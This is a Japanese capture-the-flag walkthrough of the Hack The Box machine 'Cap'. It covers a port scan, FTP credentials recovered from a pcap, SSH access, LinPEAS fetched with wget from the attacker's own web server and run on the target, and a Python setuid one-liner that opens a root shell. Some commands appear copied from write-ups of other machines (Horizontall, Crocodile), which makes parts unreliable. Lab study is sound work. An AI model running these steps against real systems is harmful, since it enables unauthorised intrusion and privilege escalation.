# Machine - Cap
　　
## port scan

```text
#script無し、全探索
nmap  -Pn -p- --min-rate 5000 -oN nmapAll.txt cap.htb
Starting Nmap 7.98 ( https://nmap.org ) at 2026-04-04 08:40 -0400
Nmap scan report for cap.htb (10.129.22.67)
Host is up (0.25s latency).
Not shown: 65532 closed tcp ports (reset)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```


## Access

### HTTPに繋いでみる。

wordpressが動いている。

http://10.129.22.67/data/0 にアクセスしてpcapをダウンロードすると、FTPのアカウント情報を見つけた。

~~~text
ID: nathan
PW: Buck3tH4TF0RM3!
~~~

### FTPに繋いでみる。

```text
┌──(kali㉿kali)-[~/htb/Crocodile]
└─$ ftp cap.htb

ftp> ls
229 Entering Extended Passive Mode (|||60440|)
150 Here comes the directory listing.
-r--------    1 1001     1001           33 Apr 04 12:02 user.txt
226 Directory send OK.

ftp> get user.flg
```

user.txtをゲットした。

### sshで接接する

~~~text
ID: nathan
PW: Buck3tH4TF0RM3!
~~~

## 管理者権限を取得

### LinPEAS

権限昇格のための情報を収集する #LinPEAS [github](https://github.com/carlospolop/PEASS-ng/tree/master/linPEAS) を実行する。

strapiサーバにはDNSがないので、kaliローカルに置いたファイルをwgetしてもっていく。

```
kali $ wget https://github.com/carlospolop/PEASS-ng/releases/download/refs%2Fpull%2F260%2Fmerge/linpeas.sh

kali $ python3 -m http.server 8000

strapi@horizontall:/tmp$ wget http://10.10.14.3:8000/linpeas.sh
strapi@horizontall:/tmp$ chmod +x linpeas.sh
strapi@horizontall:/tmp$ ./linpeas.sh

```

```
# Output to file
./linpeas.sh -a > /dev/shm/linpeas.txt #Victim
less -r /dev/shm/linpeas.txt #Read with colors
```

~~~
Files with capabilities (limited to 50):     
/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip                      
/usr/bin/ping = cap_net_raw+ep                                                
/usr/bin/traceroute6.iputils = cap_net_raw+ep
/usr/bin/mtr-packet = cap_net_raw+ep                                          
/usr/lib/x86_64-linux-gnu/gstreamer1.0/gstreamer-1.0/gst-ptp-helper = cap_net_bind_service,cap_net_admin+ep
~~~

python3 -c'import os;os.setuid(0);os.system("/bin/bash")'
